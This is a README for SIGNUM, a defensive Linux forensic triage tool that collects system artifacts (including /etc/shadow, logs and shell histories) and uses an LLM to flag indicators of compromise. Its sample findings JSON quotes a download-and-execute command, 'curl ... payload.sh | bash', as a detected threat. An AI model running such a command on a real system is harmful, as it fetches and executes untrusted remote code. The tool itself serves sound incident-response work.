# SIGNUM - AI-powered live Linux forensic triage tool

> **SIGNUM — AI-powered signal detection in live Linux artifacts**

A live Linux forensic triage tool that collects system artifacts from a running system, then uses an AI language model (Google Gemini, OpenAI, Ollama, or any OpenAI-compatible provider) to identify suspicious signals, flag indicators of compromise, and produce a risk findings report.

---

## Architecture

SIGNUM follows a two-phase, two-script design — collect first, analyze separately:

```
LIVE SYSTEM                          ANALYST WORKSTATION (can requires API key so preferable not same box)
─────────────────────────────        ─────────────────────────────────
sudo python3 signum_collector.py
  └── Collects all artifacts    ──►  python3 signum_AI_analyzer.py
       Writes to output dir              └── Reads artifacts
                                          └── Sends to Gemini/LLM
                                          └── Outputs JSON + report
```

| Script | Purpose |
|---|---|
| `signum_collector.py` | Runs on the live target as root. Collects all forensic artifacts. No internet required. |
| `signum_AI_analyzer.py`  | Reads the collected artifacts, sends to an LLM, for analysis. Internet required. |

---

## What It Collects

| # | Category | Artifacts |
|---|---|---|
| 1 | **System Info** | `uname`, hostname, uptime, `/proc/cpuinfo`, `/proc/meminfo`, `/proc/modules`, mounts, `/tmp` listing |
| 2 | **Users & Auth** | `/etc/passwd`, `/etc/shadow`, `/etc/group`, sudoers, `who`, `w`, `last`, `lastb` |
| 3 | **Processes & Network** | `ps aux`, `lsof`, `ss`, `netstat`, `iptables`, `ip route`, `/proc/net/tcp`, `/proc/net/udp`, ARP table |
| 4 | **Persistence** | All cron dirs, `/etc/crontab`, user crontabs, systemd services, `rc.local`, SSH config & keys, shell startup files, init.d scripts |
| 5 | **Logs** | `auth.log`, `syslog`, `messages`, `secure`, `kern.log`, `dmesg`, `journalctl`, audit log, wtmp/btmp |
| 6 | **Shell History** | `.bash_history`, `.zsh_history`, `.python_history`, `.mysql_history` and more — for every user |
| 7 | **`/proc` Per-PID** | `cmdline`, `environ`, `exe`, `status`, `maps` for every running process |
| 8 | **Software Inventory** | `dpkg`, `rpm`, `pip3`, `snap`, `flatpak` |
| 9 | **SUID/SGID** *(opt-in)* | Full SUID/SGID binary enumeration |

---

## Requirements

- **Python 3.8+**
- **Linux target** (collector must run on Linux; analyzer can run anywhere)
- **Root / sudo** recommended for full artifact coverage
- **Gemini API key** (free tier(1 analysis/day) at [aistudio.google.com](https://aistudio.google.com/apikey)) 

```bash
pip install openai
```

---

## Usage

### Step 1 — Collect (run on the live Linux target as root)

```bash
sudo python3 signum_collector.py -o /tmp/case001
```

**Options:**

| Flag | Description |
|---|---|
| `-o, --output-dir DIR` | Output directory (default: `./SIGNUM_<hostname>_<timestamp>`) |
| `--no-proc` | Skip per-PID `/proc` collection |
| `--no-history` | Skip shell history collection |
| `--suid-scan` | Enable SUID/SGID binary enumeration (slow) |

---

### Step 2 — Analyze (can run on any machine with the artifact directory)

**With Google Gemini (recommended — free tier):**

```bash
python3 signum_AI_analyzer.py \
  --input-dir /tmp/case001 \
  --base-url https://generativelanguage.googleapis.com/v1beta/openai/ \
  --api-key YOUR_GEMINI_API_KEY \
  --model gemini-2.5-flash
```

**With OpenAI:**

```bash
python3 signum_AI_analyzer.py \
  --input-dir /tmp/case001 \
  --base-url https://api.openai.com/v1 \
  --api-key YOUR_OPENAI_API_KEY \
  --model gpt-4o-mini
```

**With Ollama (local, no internet):**

```bash
python3 signum_AI_analyzer.py \
  --input-dir /tmp/case001 \
  --base-url http://localhost:11434/v1 \
  --api-key ollama \
  --model llama3
```

**All analyzer options:**

| Flag | Default | Description |
|---|---|---|
| `--input-dir DIR` | *(required)* | SIGNUM artifact directory |
| `--api-key KEY` | `$GEMINI_API_KEY` | LLM API key |
| `--model MODEL` | `gemini-2.5-flash` | LLM model name |
| `--base-url URL` | Gemini endpoint | API base URL |
| `--max-chars INT` | `80000` | Max characters per LLM chunk |
| `--output-dir DIR` | Same as `--input-dir` | Where to write reports |
| `--prompt-extra TEXT` | — | Extra analyst instructions to append to the prompt |

---

## Output

Two files are written to the output directory:

| File | Description |
|---|---|
| `<host>_<ts>_signum_findings.json` | Structured JSON with risk level + all findings |
| `<host>_<ts>_signum_report.txt` | Human-readable full report |

**Sample JSON findings structure:**

```json
{
  "risk_level": "high",
  "summary": "Several high-severity indicators were found...",
  "findings": [
    {
      "artifact": "SHELL HISTORY (bash_history.txt)",
      "value": "curl http://10.0.0.5/payload.sh | bash",
      "reason": "Downloads and executes a remote script — classic malware delivery method.",
      "severity": "critical",
      "mitre_tactic": "TA0002 - Execution"
    }
  ]
}
```

---

## Supported LLM Providers

| Provider | `--base-url` | Notes |
|---|---|---|
| **Google Gemini** | `https://generativelanguage.googleapis.com/v1beta/openai/` | Free tier available. Recommended. |
| **OpenAI** | `https://api.openai.com/v1` | Paid. |
| **Groq** | `https://api.groq.com/openai/v1` | Fast inference, free tier. |
| **Ollama** | `http://localhost:11434/v1` | Fully local, no internet. |
| **Any OpenAI-compat** | Your endpoint | Works with any compatible provider. |

---

## Tips

- **Re-analyze without re-collecting**: The artifact directory is self-contained — run the analyzer multiple times with different models or prompts without touching the live system again.
- **Large systems**: If you have many processes, increase `--max-chars` when using Gemini (check context window).
- **Extra focus**: Use `--prompt-extra` to focus the analysis: `--prompt-extra "Focus on cryptocurrency mining and reverse shells."`
- **Air-gapped collection**: The collector has zero dependencies and works fully offline. Collect first, then move the output directory to a machine with internet for analysis.

---


